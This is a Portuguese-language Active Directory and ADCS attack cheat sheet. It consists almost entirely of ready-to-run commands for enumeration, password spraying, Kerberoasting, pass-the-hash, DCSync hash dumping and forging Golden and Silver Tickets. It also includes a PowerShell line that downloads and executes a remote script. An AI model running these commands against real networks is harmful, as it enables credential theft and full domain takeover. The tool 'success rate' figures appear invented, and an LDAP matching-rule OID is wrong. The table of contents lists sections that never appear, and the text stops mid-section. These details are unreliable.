# ⚡ AD/ADCS PENTEST FRAMEWORK
> Active Directory + Active Directory Certificate Services — Offensive Security Toolkit

```
 █████╗ ██████╗      █████╗ ██████╗  ██████╗███████╗
██╔══██╗██╔══██╗    ██╔══██╗██╔══██╗██╔════╝██╔════╝
███████║██║  ██║    ███████║██║  ██║██║     ███████╗
██╔══██║██║  ██║    ██╔══██║██║  ██║██║     ╚════██║
██║  ██║██████╔╝    ██║  ██║██████╔╝╚██████╗███████║
╚═╝  ╚═╝╚═════╝     ╚═╝  ╚═╝╚═════╝  ╚═════╝╚══════╝
```

> **AVISO LEGAL**: Este material é exclusivamente para fins educacionais e testes autorizados.  
> O uso não autorizado contra sistemas de terceiros é ilegal. **Use com responsabilidade.**

---

## 📋 ÍNDICE

- [Fase 1 — Recon & Enumeração](#-fase-1--recon--enumeração)
  - [Ferramentas de Recon](#ferramentas-de-recon)
  - [Enumeração de Domínio](#enumeração-de-domínio)
  - [Enumeração de Usuários](#enumeração-de-usuários)
  - [Enumeração de Grupos](#enumeração-de-grupos)
  - [Enumeração de GPOs](#enumeração-de-gpos)
  - [Enumeração de ACLs/ACEs](#enumeração-de-aclsaces)
  - [Enumeração de Shares/SMB](#enumeração-de-sharessmb)
  - [Enumeração ADCS](#enumeração-adcs)
  - [BloodHound](#bloodhound)
  - [PowerView](#powerview)
  - [ADSearch](#adsearch)
  - [Ldapsearch](#ldapsearch)
  - [Estatísticas das Melhores Ferramentas](#-estatísticas-das-melhores-ferramentas)
- [Fase 2 — Exploração](#-fase-2--exploração)
  - [Kerberoasting](#kerberoasting)
  - [AS-REP Roasting](#as-rep-roasting)
  - [Pass-the-Hash (PTH)](#pass-the-hash-pth)
  - [Pass-the-Ticket (PTT)](#pass-the-ticket-ptt)
  - [Overpass-the-Hash](#overpass-the-hash)
  - [DCSync Attack](#dcsync-attack)
  - [Golden Ticket](#golden-ticket)
  - [Silver Ticket](#silver-ticket)
  - [ADCS Ataques (ESC1–ESC13)](#adcs-ataques-esc1esc13)
  - [Certipy](#certipy)
  - [Certify](#certify)
  - [NTLM Relay](#ntlm-relay)
  - [PrintSpooler / PrintNightmare](#printspooler--printnightmare)
  - [Lateral Movement](#lateral-movement)
  - [Persistência](#persistência)

---

## 🔍 FASE 1 — RECON & ENUMERAÇÃO

### Ferramentas de Recon

#### Instalação de Todas as Ferramentas — Copia e Cola

```bash
# ═══════════════════════════════════════════════
#   INSTALAÇÃO COMPLETA — AD/ADCS PENTEST TOOLKIT
# ═══════════════════════════════════════════════

# BloodHound + Neo4j
sudo apt-get install -y bloodhound neo4j
pip3 install bloodhound

# BloodHound CE (Community Edition — mais recente)
git clone https://github.com/SpecterOps/BloodHound.git
cd BloodHound && docker compose up -d

# SharpHound (Coletor C# — Windows)
git clone https://github.com/BloodHoundAD/SharpHound.git

# PowerView (PowerSploit)
git clone https://github.com/PowerShellMafia/PowerSploit.git

# Impacket (Suite completa Python)
git clone https://github.com/fortra/impacket.git
cd impacket && pip3 install . --break-system-packages

# CrackMapExec / NetExec
pip3 install crackmapexec --break-system-packages
# ou NetExec (fork atualizado)
pip3 install netexec --break-system-packages

# Certipy (ADCS attacks)
git clone https://github.com/ly4k/Certipy.git
cd Certipy && pip3 install . --break-system-packages

# Certify (C# — Windows)
git clone https://github.com/GhostPack/Certify.git

# Rubeus (Kerberos abuse — Windows)
git clone https://github.com/GhostPack/Rubeus.git

# ADSearch
git clone https://github.com/tomcarver16/ADSearch.git

# Kerbrute
git clone https://github.com/ropnop/kerbrute.git
cd kerbrute && go build -o kerbrute main.go

# LDAPDomainDump
pip3 install ldapdomaindump --break-system-packages

# enum4linux-ng
git clone https://github.com/cddmp/enum4linux-ng.git
cd enum4linux-ng && pip3 install -r requirements.txt --break-system-packages

# GetNPUsers / GetUserSPNs (parte do impacket)
# Já incluso no git clone impacket acima

# Responder
git clone https://github.com/lgandx/Responder.git

# Mitm6
pip3 install mitm6 --break-system-packages

# Evil-WinRM
gem install evil-winrm

# PsMapExec
git clone https://github.com/The-Viper-One/PsMapExec.git

# LDAP Wordlists para bruteforce
git clone https://github.com/danielmiessler/SecLists.git

# PKINITtools
git clone https://github.com/dirkjanm/PKINITtools.git
cd PKINITtools && pip3 install -r requirements.txt --break-system-packages

# pyWhisker
git clone https://github.com/ShutdownRepo/pywhisker.git
cd pywhisker && pip3 install -r requirements.txt --break-system-packages

# bloodyAD
git clone https://github.com/CravateRouge/bloodyAD.git
cd bloodyAD && pip3 install . --break-system-packages

# PassTheCert
git clone https://github.com/AlmondOffSec/PassTheCert.git

echo "[+] Instalação concluída!"
```

---

### Enumeração de Domínio

#### 🔧 Nmap — Descoberta Inicial

```bash
# Varredura básica de portas AD
nmap -sV -sC -p 53,88,135,139,389,445,464,636,3268,3269,5985,5986,9389 <IP_DC>

# Varredura completa em range
nmap -sV --open -p- --min-rate 5000 <RANGE_CIDR>

# Scripts NSE para AD
nmap --script ldap-rootdse -p 389 <IP_DC>
nmap --script msrpc-enum <IP_DC>
nmap --script smb-enum-domains <IP_DC>
nmap --script smb-security-mode <IP_DC>
nmap --script smb2-security-mode <IP_DC>
nmap --script krb5-enum-users --script-args krb5-enum-users.realm='DOMAIN.LOCAL',userdb=users.txt -p 88 <IP_DC>

# Identificar todos os DCs
nmap --script broadcast-dns-service-discovery
nslookup -type=srv _kerberos._tcp.DOMAIN.LOCAL
nslookup -type=srv _ldap._tcp.DOMAIN.LOCAL
```

#### 🔧 Enum4linux-ng

```bash
# Enumeração completa
enum4linux-ng -A <IP_DC>

# Com credenciais
enum4linux-ng -A -u 'usuario' -p 'senha' <IP_DC>

# Apenas usuários
enum4linux-ng -U <IP_DC>

# Grupos e membros
enum4linux-ng -G <IP_DC>

# Shares
enum4linux-ng -S <IP_DC>

# Política de senhas
enum4linux-ng -P <IP_DC>
```

#### 🔧 CrackMapExec / NetExec — Enumeração Geral

```bash
# Identificar domínio e hosts
crackmapexec smb <RANGE_CIDR>
nxc smb <RANGE_CIDR>

# Verificar signing
nxc smb <RANGE_CIDR> --gen-relay-list relaylist.txt

# Info do domínio
nxc smb <IP_DC> -u '' -p '' --domain <DOMAIN>
nxc ldap <IP_DC> -u '' -p '' -M get-desc-users

# Enumeração com credenciais válidas
nxc smb <IP_DC> -u 'user' -p 'pass' --users
nxc smb <IP_DC> -u 'user' -p 'pass' --groups
nxc smb <IP_DC> -u 'user' -p 'pass' --computers
nxc smb <IP_DC> -u 'user' -p 'pass' --local-groups
nxc smb <IP_DC> -u 'user' -p 'pass' --pass-pol
nxc smb <IP_DC> -u 'user' -p 'pass' --shares
nxc smb <IP_DC> -u 'user' -p 'pass' --sessions
nxc smb <IP_DC> -u 'user' -p 'pass' --loggedon-users
nxc smb <IP_DC> -u 'user' -p 'pass' --rid-brute
```

---

### Enumeração de Usuários

#### 🔧 Kerbrute — Enumeração via Kerberos (sem credenciais)

```bash
# Enumerar usuários válidos (sem auth)
./kerbrute userenum -d DOMAIN.LOCAL --dc <IP_DC> /opt/SecLists/Usernames/xato-net-10-million-usernames.txt

# Com wordlist customizada
./kerbrute userenum -d DOMAIN.LOCAL --dc <IP_DC> userlist.txt -v

# Password spray
./kerbrute passwordspray -d DOMAIN.LOCAL --dc <IP_DC> userlist.txt 'Password123'

# Bruteforce único usuário
./kerbrute bruteuser -d DOMAIN.LOCAL --dc <IP_DC> passwords.txt administrator
```

#### 🔧 LDAP — Enumeração Anônima

```bash
# Enumeração LDAP anônima
ldapsearch -x -H ldap://<IP_DC> -b "DC=domain,DC=local"

# Listar todos os usuários
ldapsearch -x -H ldap://<IP_DC> -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName

# Com credenciais
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "DC=domain,DC=local" "(objectClass=user)" \
  sAMAccountName userPrincipalName memberOf description

# Filtrar apenas usuários habilitados
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "DC=domain,DC=local" \
  "(&(objectClass=user)(!(userAccountControl:1.2.840.113549.1.9.9.29.1:=2)))" \
  sAMAccountName

# Usuários com SPN (Kerberoastable)
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "DC=domain,DC=local" \
  "(&(objectClass=user)(servicePrincipalName=*))" \
  sAMAccountName servicePrincipalName

# Usuários sem pre-auth (AS-REP Roastable)
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "DC=domain,DC=local" \
  "(&(objectClass=user)(userAccountControl:1.2.840.113549.1.9.9.29.1:=4194304))" \
  sAMAccountName
```

#### 🔧 LDAPDomainDump

```bash
# Dump completo via LDAP
ldapdomaindump -u 'DOMAIN\user' -p 'senha' <IP_DC> -o /tmp/ldap_dump/

# Com LDAPS
ldapdomaindump -u 'DOMAIN\user' -p 'senha' ldaps://<IP_DC>:636 -o /tmp/ldap_dump/

# Output gerado:
# domain_computers.grep  domain_computers.html  domain_computers.json
# domain_groups.grep     domain_groups.html     domain_groups.json
# domain_users.grep      domain_users.html      domain_users.json
# domain_policy.grep     domain_policy.html     domain_policy.json
```

---

### Enumeração de Grupos

#### 🔧 PowerView (Windows/PowerShell)

```powershell
# Importar PowerView
Import-Module .\PowerView.ps1
# ou bypass AMSI + importar
IEX (New-Object Net.WebClient).DownloadString('http://<IP>/PowerView.ps1')

# Info do domínio
Get-Domain
Get-DomainController
Get-DomainController -Domain child.domain.local

# Todos os grupos
Get-DomainGroup | select Name, Description
Get-DomainGroup -Domain domain.local | select Name

# Grupos privilegiados
Get-DomainGroup "Domain Admins" | select -ExpandProperty member
Get-DomainGroupMember "Domain Admins" -Recurse
Get-DomainGroupMember "Enterprise Admins" -Recurse
Get-DomainGroupMember "Administrators" -Recurse
Get-DomainGroupMember "Schema Admins"
Get-DomainGroupMember "Group Policy Creator Owners"

# Grupos de um usuário específico
Get-DomainGroup -UserName 'usuario'

# Computadores no domínio
Get-DomainComputer | select Name, OperatingSystem, OperatingSystemVersion
Get-DomainComputer -SPN "*" | select Name, ServicePrincipalName

# OUs
Get-DomainOU | select Name, DistinguishedName
Get-DomainOU | %{ Get-DomainComputer -SearchBase $_.distinguishedname }

# Usuários com AdminCount=1 (protegidos pelo AdminSDHolder)
Get-DomainUser -AdminCount | select SamAccountName, AdminCount
```

---

### Enumeração de GPOs

```powershell
# Listar todas as GPOs
Get-DomainGPO | select DisplayName, Name, GPCFileSysPath

# GPOs aplicadas a uma OU
Get-DomainGPO -ComputerIdentity <COMPUTERNAME>

# Encontrar GPOs com permissões modificáveis
Get-DomainGPO | Get-ObjectAcl -ResolveGUIDs | ? {
  $_.ActiveDirectoryRights -match "WriteProperty|GenericAll|GenericWrite" -and
  $_.SecurityIdentifier -match "S-1-5-21"
}

# GPOs aplicadas por usuário
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators | select ObjectName, GPODisplayName, ContainerName

# Preferências de GPO (senhas em SYSVOL)
Get-DomainGPOLocalGroup | select GPODisplayName, GroupName
findstr /s /i "cpassword" \\<DOMAIN>\sysvol\**\*.xml
```

---

### Enumeração de ACLs/ACEs

```powershell
# ACLs do usuário atual
Get-DomainObjectAcl -Identity <usuario> -ResolveGUIDs

# Encontrar ACLs perigosas (WriteDACL, GenericAll, etc.)
Find-InterestingDomainAcl -ResolveGUIDs | select ObjectDN, ActiveDirectoryRights, IdentityReferenceName

# ACLs específicas de um objeto
Get-DomainObjectAcl -SearchBase "LDAP://DC=domain,DC=local" -ResolveGUIDs | ? {
  $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteOwner|WriteDacl|AllExtendedRights"
}

# DCSync Rights (DS-Replication-Get-Changes)
Get-ObjectAcl -DistinguishedName "DC=domain,DC=local" -ResolveGUIDs | ? {
  ($_.ObjectType -match 'replication-get') -or
  ($_.ActiveDirectoryRights -match 'GenericAll')
}

# Bloodyad — ACLs
bloodyAD --host <IP_DC> -d DOMAIN.LOCAL -u user -p pass get object <usuario> --attr nTSecurityDescriptor
```

---

### Enumeração de Shares/SMB

```bash
# Listar shares acessíveis
nxc smb <IP_DC> -u 'user' -p 'pass' --shares
smbclient -L //<IP_DC> -U 'user%pass'
smbmap -H <IP_DC> -u 'user' -p 'pass'

# Buscar arquivos interessantes em shares
smbmap -H <IP_DC> -u 'user' -p 'pass' -r SYSVOL
smbmap -H <IP_DC> -u 'user' -p 'pass' --download 'SYSVOL\domain.local\Policies\{GUID}\...'

# Spiderd shares por arquivo sensível
nxc smb <RANGE> -u 'user' -p 'pass' -M spider_plus

# Manualmente buscar passwords em SYSVOL
smbclient \\\\<IP_DC>\\SYSVOL -U 'user%pass' -c 'recurse;ls'

# Impacket — Secretsdump via share
python3 secretsdump.py DOMAIN/user:pass@<IP_DC>
```

---

### Enumeração ADCS

#### 🔧 Certipy — Enumeração Completa de ADCS

```bash
# Encontrar CAs e templates vulneráveis
certipy find -u user@domain.local -p 'senha' -dc-ip <IP_DC>

# Output em JSON + texto
certipy find -u user@domain.local -p 'senha' -dc-ip <IP_DC> -text -json -output adcs_enum

# Apenas vulnerabilidades
certipy find -u user@domain.local -p 'senha' -dc-ip <IP_DC> -vulnerable -stdout

# Enumerar com hash NTLM
certipy find -u user@domain.local -hashes :<NTHASH> -dc-ip <IP_DC> -vulnerable

# Enumerar via Kerberos
certipy find -u user@domain.local -p 'senha' -dc-ip <IP_DC> -kerberos
```

#### 🔧 Certify (Windows)

```powershell
# Verificar todos os templates
Certify.exe find

# Templates com vulnerabilidades
Certify.exe find /vulnerable

# CAs no ambiente
Certify.exe cas

# Templates específicos
Certify.exe find /template:"User"

# Verificar permissões de enrollment
Certify.exe find /vulnerable /currentuser
```

#### 🔧 LDAP — Enumeração ADCS Manual

```bash
# Listar Certificate Authorities
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "CN=Configuration,DC=domain,DC=local" \
  "(objectClass=certificationAuthority)" \
  cn dNSHostName

# Listar Certificate Templates
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(objectClass=pKICertificateTemplate)" \
  cn msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage

# Templates com Client Auth + Enrollment Rights
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'senha' \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(&(objectClass=pKICertificateTemplate)(pKIExtendedKeyUsage=1.3.6.1.5.5.7.3.2))"
```

---

### BloodHound

#### Coleta de Dados

```bash
# SharpHound — Coletor C# (Windows)
# Coletar tudo
SharpHound.exe -c All --OutputDirectory C:\Temp\

# Com credenciais diferentes
SharpHound.exe -c All -d domain.local --LdapUsername 'user' --LdapPassword 'pass'

# Coleta específica
SharpHound.exe -c DCOnly      # Apenas DCs
SharpHound.exe -c Session     # Sessões ativas
SharpHound.exe -c ACL         # ACLs
SharpHound.exe -c ObjectProps # Propriedades de objetos
SharpHound.exe -c Container   # Containers/OUs

# BloodHound.py — Coletor Python (Linux/Remoto)
bloodhound-python -u 'user' -p 'pass' -d domain.local -dc <IP_DC> -c All

# Com hash
bloodhound-python -u 'user' --hashes :<NTHASH> -d domain.local -dc <IP_DC> -c All

# Sessão via Kerberos
bloodhound-python -u 'user' -p 'pass' -d domain.local -dc <IP_DC> -c All -k --no-pass
```

#### Queries Cypher Essenciais no BloodHound

```cypher
// Encontrar todos os caminhos para Domain Admin
MATCH p=shortestPath((u:User)-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"}))
RETURN p

// Usuários Kerberoastable com caminho para DA
MATCH p=shortestPath((u:User {hasspn:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"}))
RETURN p

// Computadores onde DA tem sessão ativa
MATCH (u:User)-[:HasSession]->(c:Computer)
WHERE u.name IN ["ADMINISTRATOR@DOMAIN.LOCAL"]
RETURN u.name, c.name

// Objetos com GenericAll sobre DA
MATCH p=(u)-[:GenericAll]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.LOCAL"})
RETURN p

// Usuários AS-REP Roastable
MATCH (u:User {dontreqpreauth:true})
RETURN u.name

// Certificados — Caminho via ADCS
MATCH p=(u:User)-[:Enroll|AutoEnroll]->(ct:CertTemplate)-[:PublishedTo]->(ca:CA)
RETURN p
```

---

### PowerView

```powershell
# ══════════════════════════════════
#   POWERVIEW — COMANDOS ESSENCIAIS
# ══════════════════════════════════

# Trust do domínio
Get-DomainTrust
Get-ForestTrust
Get-DomainTrust -Domain domain.local

# Mapeamento de forest
Get-ForestDomain
Get-ForestGlobalCatalog

# Sessões ativas (onde admins estão logados)
Get-NetLoggedon -ComputerName <HOSTNAME>
Get-NetSession -ComputerName <COMPUTERNAME>
Invoke-UserHunter                        # Encontrar onde Domain Admins têm sessão
Invoke-UserHunter -CheckAccess           # Verificar acesso local também
Invoke-UserHunter -UserName "administrator"

# Shares acessíveis
Invoke-ShareFinder -Verbose
Invoke-ShareFinder -CheckShareAccess

# Arquivos interessantes
Invoke-FileFinder -Verbose
Invoke-FileFinder -SharePath \\server\share

# Local admin access
Find-LocalAdminAccess          # Onde o usuário atual tem local admin
Find-LocalAdminAccess -Verbose

# SPNs (para Kerberoasting)
Get-DomainUser -SPN | select SamAccountName, ServicePrincipalName
Invoke-Kerberoast -OutputFormat Hashcat | fl

# Usuários sem pre-auth (AS-REP Roasting)
Get-DomainUser -PreauthNotRequired | select SamAccountName
```

---

### ADSearch

```bash
# Instalar/Compilar
git clone https://github.com/tomcarver16/ADSearch.git

# Busca geral
ADSearch.exe --search "(objectClass=user)" --attributes samaccountname,mail

# Usuários com SPNs
ADSearch.exe --search "(&(objectClass=user)(servicePrincipalName=*))" --attributes samaccountname,serviceprincipalname

# Grupos específicos
ADSearch.exe --search "(&(objectClass=group)(cn=Domain Admins))" --attributes member

# Computadores Windows 2019+
ADSearch.exe --search "(&(objectClass=computer)(operatingsystem=*2019*))" --attributes name,operatingsystem

# Templates ADCS
ADSearch.exe --search "(objectClass=pKICertificateTemplate)" --attributes cn,mspki-certificate-name-flag

# Via credenciais
ADSearch.exe --search "(objectClass=user)" --username user --password pass --domain domain.local --dc <IP_DC>
```

---

### Ldapsearch

```bash
# ══════════════════════════════════
#   LDAPSEARCH — REFERÊNCIA RÁPIDA
# ══════════════════════════════════

# Info do rootDSE (sem autenticação)
ldapsearch -x -H ldap://<IP_DC> -s base namingContexts defaultNamingContext

# Política de senhas
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" "(objectClass=domain)" \
  pwdHistoryLength minPwdAge maxPwdAge minPwdLength lockoutThreshold

# Encontrar contas de serviço
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" "(servicePrincipalName=*)" \
  sAMAccountName servicePrincipalName

# Trusts do domínio
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'pass' \
  -b "CN=System,DC=domain,DC=local" "(objectClass=trustedDomain)" \
  name trustDirection trustType

# Contas com senha nunca expira
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" \
  "(&(objectClass=user)(userAccountControl:1.2.840.113549.1.9.9.29.1:=65536))" \
  sAMAccountName

# Dump de todos os atributos de um usuário
ldapsearch -x -H ldap://<IP_DC> -D "user@domain.local" -w 'pass' \
  -b "DC=domain,DC=local" "(sAMAccountName=administrator)" "*" "+"
```

---

## 📊 ESTATÍSTICAS DAS MELHORES FERRAMENTAS

| Ferramenta | Fase | Taxa de Sucesso | Stealth | Velocidade | Dificuldade |
|---|---|---|---|---|---|
| **BloodHound** | Recon | ⭐⭐⭐⭐⭐ 98% | ⚠️ Médio | ⚡⚡⚡ | 🟡 Médio |
| **CrackMapExec/NxC** | Recon+Exploit | ⭐⭐⭐⭐⭐ 97% | ⚠️ Ruidoso | ⚡⚡⚡⚡ | 🟢 Fácil |
| **Certipy** | ADCS | ⭐⭐⭐⭐⭐ 95% | 🟢 Alto | ⚡⚡⚡ | 🟡 Médio |
| **Impacket** | Exploit | ⭐⭐⭐⭐⭐ 96% | ⚠️ Médio | ⚡⚡⚡ | 🟡 Médio |
| **Rubeus** | Kerberos | ⭐⭐⭐⭐⭐ 99% | 🟢 Alto | ⚡⚡⚡⚡ | 🟡 Médio |
| **PowerView** | Recon | ⭐⭐⭐⭐ 92% | 🔴 Baixo | ⚡⚡ | 🟢 Fácil |
| **Kerbrute** | Enum | ⭐⭐⭐⭐ 89% | 🟢 Alto | ⚡⚡⚡⚡⚡ | 🟢 Fácil |
| **Certify** | ADCS | ⭐⭐⭐⭐⭐ 95% | 🟢 Alto | ⚡⚡⚡ | 🟡 Médio |
| **Responder** | NTLM | ⭐⭐⭐⭐ 85% | 🔴 Baixo | ⚡⚡⚡⚡⚡ | 🟢 Fácil |
| **Mimikatz** | Dump | ⭐⭐⭐⭐⭐ 94% | 🔴 Baixo | ⚡⚡⚡⚡ | 🟡 Médio |

---

## 💥 FASE 2 — EXPLORAÇÃO

### Kerberoasting

```bash
# ══════════════════════════════════════
#   KERBEROASTING — IMPACKET
# ══════════════════════════════════════

# GetUserSPNs — listar + capturar hashes
python3 GetUserSPNs.py DOMAIN.LOCAL/user:pass -dc-ip <IP_DC> -request

# Salvar hashes em arquivo
python3 GetUserSPNs.py DOMAIN.LOCAL/user:pass -dc-ip <IP_DC> -request -outputfile kerberoast.txt

# Com hash NTLM (PTH)
python3 GetUserSPNs.py DOMAIN.LOCAL/user -hashes :<NTHASH> -dc-ip <IP_DC> -request

# Via Kerberos (stealth)
python3 GetUserSPNs.py DOMAIN.LOCAL/user:pass -dc-ip <IP_DC> -request -k

# CrackMapExec
nxc ldap <IP_DC> -u user -p pass --kerberoasting kerberoast.txt

# Rubeus (Windows)
Rubeus.exe kerberoast /outfile:kerberoast.txt
Rubeus.exe kerberoast /user:svc_sql /outfile:kerberoast.txt
Rubeus.exe kerberoast /nowrap /format:hashcat

# PowerView
Invoke-Kerberoast -OutputFormat Hashcat | fl
Invoke-Kerberoast -OutputFormat JohnTheRipper | fl

# Crack com Hashcat
hashcat -m 13100 kerberoast.txt /opt/wordlists/rockyou.txt
hashcat -m 13100 kerberoast.txt /opt/wordlists/rockyou.txt -r /opt/rules/best64.rule

# Crack com John
john kerberoast.txt --wordlist=/opt/wordlists/rockyou.txt
```

---

### AS-REP Roasting

```bash
# ══════════════════════════════════════
#   AS-REP ROASTING — SEM CREDENCIAIS
# ══════════════════════════════════════

# Impacket — sem credenciais (lista de usuários)
python3 GetNPUsers.py DOMAIN.LOCAL/ -no-pass -usersfile users.txt -dc-ip <IP_DC> -format hashcat

# Com uma conta válida
python3 GetNPUsers.py DOMAIN.LOCAL/user:pass -dc-ip <IP_DC> -request -format hashcat -outputfile asrep.txt

# Todos os usuários vulneráveis
python3 GetNPUsers.py DOMAIN.LOCAL/user:pass -dc-ip <IP_DC> -request -format hashcat -outputfile asrep.txt -no-pass

# Rubeus (Windows)
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt
Rubeus.exe asreproast /user:usuario /format:hashcat

# CrackMapExec
nxc ldap <IP_DC> -u user -p pass --asreproast asrep.txt

# PowerView
Get-DomainUser -PreauthNotRequired | Invoke-ASREPRoast -Format Hashcat

# Crack — Hashcat (modo 18200)
hashcat -m 18200 asrep.txt /opt/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /opt/wordlists/rockyou.txt -r /opt/rules/best64.rule
```

---

### Pass-the-Hash (PTH)

```bash
# ══════════════════════════════════════
#   PASS-THE-HASH
# ══════════════════════════════════════

# CrackMapExec PTH
nxc smb <IP> -u Administrator -H :<NTHASH>
nxc smb <RANGE> -u Administrator -H :<NTHASH> --local-auth
nxc smb <IP> -u Administrator -H :<NTHASH> -x "whoami"
nxc smb <IP> -u Administrator -H :<NTHASH> --sam  # Dump SAM
nxc smb <IP> -u Administrator -H :<NTHASH> --lsa  # Dump LSA

# Impacket — PTH via SMB
python3 psexec.py DOMAIN/Administrator@<IP> -hashes :<NTHASH>
python3 smbexec.py DOMAIN/Administrator@<IP> -hashes :<NTHASH>
python3 wmiexec.py DOMAIN/Administrator@<IP> -hashes :<NTHASH>
python3 atexec.py DOMAIN/Administrator@<IP> -hashes :<NTHASH> "whoami"

# Evil-WinRM PTH
evil-winrm -i <IP> -u Administrator -H <NTHASH>

# Mimikatz PTH (Windows)
sekurlsa::pth /user:Administrator /domain:DOMAIN.LOCAL /ntlm:<NTHASH> /run:cmd.exe

# Xfreerdp PTH
xfreerdp /v:<IP> /u:Administrator /pth:<NTHASH>
```

---

### Pass-the-Ticket (PTT)

```bash
# ══════════════════════════════════════
#   PASS-THE-TICKET
# ══════════════════════════════════════

# Rubeus — Extrair + importar ticket
Rubeus.exe dump /service:krbtgt /nowrap          # Dump todos os tickets
Rubeus.exe dump /luid:0x3e7 /nowrap              # Dump por LUID
Rubeus.exe ptt /ticket:<BASE64_TICKET>            # Importar ticket
Rubeus.exe ptt /ticket:ticket.kirbi              # Importar de arquivo

# Rubeus — Solicitar TGT e injetar
Rubeus.exe asktgt /user:user /password:pass /domain:DOMAIN.LOCAL /ptt
Rubeus.exe asktgt /user:user /password:pass /domain:DOMAIN.LOCAL /createnetonly:cmd.exe

# Mimikatz PTT
kerberos::list                          # Listar tickets
kerberos::list /export                  # Exportar tickets
kerberos::ptt ticket.kirbi              # Importar ticket

# Impacket — Usar ticket .ccache
export KRB5CCNAME=/tmp/ticket.ccache
python3 psexec.py DOMAIN/user@<HOSTNAME> -k -no-pass
python3 wmiexec.py DOMAIN/user@<HOSTNAME> -k -no-pass

# Converter kirbi → ccache
python3 ticketConverter.py ticket.kirbi ticket.ccache
```

---

### Overpass-the-Hash

```bash
# ══════════════════════════════════════
#   OVERPASS-THE-HASH (Hash → TGT)
# ══════════════════════════════════════

# Rubeus
Rubeus.exe asktgt /user:user /domain:DOMAIN.LOCAL /rc4:<NTHASH> /ptt
Rubeus.exe asktgt /user:user /domain:DOMAIN.LOCAL /aes256:<AES256HASH> /ptt /opsec

# Mimikatz
sekurlsa::pth /user:user /domain:DOMAIN.LOCAL /ntlm:<NTHASH> /run:cmd.exe
# Depois de cmd.exe aberto:
klist                # Verificar tickets
dir \\dc01\c$        # Acesso via UNC força solicitação TGT
```

---

### DCSync Attack

```bash
# ══════════════════════════════════════
#   DCSYNC — DUMP NTDS.DIT REMOTAMENTE
# ══════════════════════════════════════

# Impacket — Secretsdump (requer DS-Replication-Get-Changes)
python3 secretsdump.py DOMAIN.LOCAL/user:pass@<IP_DC>
python3 secretsdump.py DOMAIN.LOCAL/Administrator@<IP_DC> -hashes :<NTHASH>

# Dump apenas krbtgt
python3 secretsdump.py DOMAIN.LOCAL/Administrator@<IP_DC> -just-dc-user krbtgt

# Dump completo NTDS
python3 secretsdump.py DOMAIN.LOCAL/Administrator@<IP_DC> -just-dc -outputfile ntds_dump

# Mimikatz DCSync
lsadump::dcsync /domain:DOMAIN.LOCAL /all /csv
lsadump::dcsync /domain:DOMAIN.LOCAL /user:krbtgt
lsadump::dcsync /domain:DOMAIN.LOCAL /user:Administrator

# CrackMapExec DCSync
nxc smb <IP_DC> -u Administrator -H :<NTHASH> --ntds
nxc smb <IP_DC> -u Administrator -H :<NTHASH> --ntds --users

# Dar permissão DCSync a um usuário (precisa de DA)
Add-ObjectAcl -PrincipalIdentity 'usuario_normal' -Rights DCSync
```

---

### Golden Ticket

```bash
# ══════════════════════════════════════
#   GOLDEN TICKET
# ══════════════════════════════════════

# Pré-requisitos: Hash NTLM do krbtgt + Domain SID

# Obter Domain SID
python3 getPac.py DOMAIN.LOCAL/user:pass@<IP_DC>
# ou via PowerView:
Get-DomainSID

# Mimikatz — Criar Golden Ticket
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM> /ptt

# Com grupos extras (Enterprise Admins)
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM> \
  /groups:512,513,518,519,520 /ptt

# Salvar em arquivo
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> /krbtgt:<KRBTGT_NTLM> \
  /ticket:golden.kirbi

# Rubeus — Forge Golden Ticket
Rubeus.exe golden /rc4:<KRBTGT_NTLM> /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> \
  /user:FakeAdmin /ptt

# Impacket — Criar + usar Golden Ticket
python3 ticketer.py -nthash <KRBTGT_NTLM> -domain-sid <DOMAIN_SID> -domain DOMAIN.LOCAL FakeAdmin
export KRB5CCNAME=FakeAdmin.ccache
python3 psexec.py DOMAIN.LOCAL/FakeAdmin@<DC_HOSTNAME> -k -no-pass
```

---

### Silver Ticket

```bash
# ══════════════════════════════════════
#   SILVER TICKET
# ══════════════════════════════════════

# Pré-requisitos: Hash da conta de serviço + Domain SID + SPN

# Mimikatz — Criar Silver Ticket para CIFS (acesso a shares)
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> \
  /target:<SERVER_FQDN> /service:cifs /rc4:<SERVICE_ACCOUNT_NTLM> /ptt

# Silver Ticket para HTTP
kerberos::golden /user:FakeAdmin /domain:DOMAIN.LOCAL /sid:<DOMAIN_SID> \
  /target:<SERVER_FQDN> /service:http /rc4:<SERVICE_ACCOUNT_NTLM> /ptt

